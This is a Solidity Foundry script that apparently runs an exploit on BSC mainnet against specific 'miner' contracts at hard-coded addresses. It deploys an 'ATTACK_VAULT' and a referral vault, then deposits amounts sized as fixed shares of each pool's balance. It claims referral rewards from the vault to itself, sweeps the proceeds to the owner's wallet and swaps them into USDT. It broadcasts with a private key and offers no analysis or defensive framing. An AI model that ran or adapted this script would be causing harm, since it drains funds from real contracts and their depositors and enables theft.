// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;
import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {RefVault, ApplePieVault, IERC20V} from "../src/ApplePieVault.sol";

interface IRouterS {
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline) external payable returns (uint[] memory amounts);
    function swapExactTokensForTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory amounts);
}
interface IWBNBS is IERC20V { function deposit() external payable; }

contract ApplePieExecute is Script {
    address constant BUSD_OLD = 0x80BA0231ef8264467B38A7858672eF17664e43aE;
    address constant CAKE_CURRENT = 0x4356c2d63e9376024e7E953e18cfC7125e643eE5;
    address constant CAKE_OLD = 0xE14Cfe7B3A155Ea27ED24A3301B1A061499C24c9;
    address constant NATIVE_OLD = 0xCB84B415bD61839d4AF48F2926aa05D4039429c2;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    function _chain() internal view {
        require(block.chainid == 56, "chain != BSC 56");
    }

    function runDeposit() external {
        _chain();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        address refVault = vm.envOr("REF_VAULT", address(0));
        address vaultAddr = vm.envOr("ATTACK_VAULT", address(0));
        uint256 bnbForBusd = vm.envOr("BNB_FOR_BUSD", uint256(0.0017 ether));
        uint256 bnbForCake = vm.envOr("BNB_FOR_CAKE", uint256(0.0018 ether));
        require(IERC20V(BUSD).balanceOf(BUSD_OLD) > 0, "pool empty");
        require(IERC20V(CAKE).balanceOf(CAKE_CURRENT) > 0 && IERC20V(CAKE).balanceOf(CAKE_OLD) > 0, "cake pools");
        uint256 Ab = IERC20V(BUSD).balanceOf(BUSD_OLD) * 36 / 100;
        uint256 Acc = IERC20V(CAKE).balanceOf(CAKE_CURRENT) * 36 / 100;
        uint256 Aco = IERC20V(CAKE).balanceOf(CAKE_OLD) * 36 / 100;
        uint256 An = NATIVE_OLD.balance * 55 / 100;
        require(owner.balance >= bnbForBusd + bnbForCake + An, "insufficient BNB");
        vm.startBroadcast(pk);
        if (refVault == address(0)) {
            refVault = address(new RefVault());
        }
        if (vaultAddr == address(0)) {
            vaultAddr = address(new ApplePieVault(refVault));
        }
        address[] memory pB = new address[](2); pB[0] = WBNB; pB[1] = BUSD;
        address[] memory pC = new address[](2); pC[0] = WBNB; pC[1] = CAKE;
        IRouterS(ROUTER).swapExactETHForTokens{value: bnbForBusd}(Ab, pB, vaultAddr, block.timestamp);
        IRouterS(ROUTER).swapExactETHForTokens{value: bnbForCake}(Acc + Aco, pC, vaultAddr, block.timestamp);
        ApplePieVault(payable(vaultAddr)).depositToken(BUSD_OLD, BUSD, Ab);
        ApplePieVault(payable(vaultAddr)).depositToken(CAKE_CURRENT, CAKE, Acc);
        ApplePieVault(payable(vaultAddr)).depositToken(CAKE_OLD, CAKE, Aco);
        ApplePieVault(payable(vaultAddr)).depositNative{value: An}(NATIVE_OLD);
        RefVault(payable(refVault)).claim(BUSD_OLD, BUSD);
        RefVault(payable(refVault)).claim(CAKE_CURRENT, CAKE);
        RefVault(payable(refVault)).claim(CAKE_OLD, CAKE);
        RefVault(payable(refVault)).claim(NATIVE_OLD, address(0));
        ApplePieVault(payable(vaultAddr)).sweepToken(BUSD, owner);
        ApplePieVault(payable(vaultAddr)).sweepToken(CAKE, owner);
        vm.stopBroadcast();
        console2.log("REF_VAULT", refVault);
        console2.log("ATTACK_VAULT", vaultAddr);
        console2.log("A_BUSD", Ab);
        console2.log("A_CAKE_CURRENT", Acc);
        console2.log("A_CAKE_OLD", Aco);
        console2.log("A_NATIVE_OLD", An);
    }

    function runClaim() external {
        _chain();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address vaultAddr = vm.envAddress("ATTACK_VAULT");
        bool includeNative = vm.envOr("INCLUDE_NATIVE", false);
        uint256 n = includeNative ? 4 : 3;
        address[] memory miners = new address[](n);
        address[] memory tokens = new address[](n);
        miners[0] = BUSD_OLD; tokens[0] = BUSD;
        miners[1] = CAKE_CURRENT; tokens[1] = CAKE;
        miners[2] = CAKE_OLD; tokens[2] = CAKE;
        if (includeNative) { miners[3] = NATIVE_OLD; tokens[3] = address(0); }
        vm.startBroadcast(pk);
        ApplePieVault(payable(vaultAddr)).claimAll(miners, tokens);
        vm.stopBroadcast();
        console2.log("CLAIMED", n);
    }

    function runExit() external {
        _chain();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        address vaultAddr = vm.envAddress("ATTACK_VAULT");
        uint256 gasReserve = vm.envOr("GAS_RESERVE_WEI", uint256(0.001 ether));
        vm.startBroadcast(pk);
        _claimAll4(vaultAddr);
        _exitToken(owner, BUSD, USDT);
        _exitToken(owner, CAKE, USDT);
        _exitNative(owner, gasReserve);
        vm.stopBroadcast();
        console2.log("OWNER_USDT", IERC20V(USDT).balanceOf(owner));
        console2.log("OWNER_BNB_RESERVE", owner.balance);
    }

    function _claimAll4(address vaultAddr) internal {
        address[] memory miners = new address[](4);
        address[] memory tokens = new address[](4);
        miners[0]=BUSD_OLD; tokens[0]=BUSD;
        miners[1]=CAKE_CURRENT; tokens[1]=CAKE;
        miners[2]=CAKE_OLD; tokens[2]=CAKE;
        miners[3]=NATIVE_OLD; tokens[3]=address(0);
        ApplePieVault(payable(vaultAddr)).claimAll(miners, tokens);
    }

    function _exitToken(address owner, address token, address outToken) internal {
        uint256 b = IERC20V(token).balanceOf(owner);
        if (b == 0) return;
        IERC20V(token).approve(ROUTER, b);
        address[] memory path = new address[](2);
        path[0] = token; path[1] = outToken;
        IRouterS(ROUTER).swapExactTokensForTokens(b, 0, path, owner, block.timestamp);
    }

    function _exitNative(address owner, uint256 gasReserve) internal {
        uint256 bnbBal = owner.balance;
        if (bnbBal <= gasReserve) return;
        uint256 wrapAmt = bnbBal - gasReserve;
        IWBNBS(WBNB).deposit{value: wrapAmt}();
        IERC20V(WBNB).approve(ROUTER, wrapAmt);
        address[] memory path = new address[](2);
        path[0] = WBNB; path[1] = USDT;
        IRouterS(ROUTER).swapExactTokensForTokens(wrapAmt, 0, path, owner, block.timestamp);
    }
}
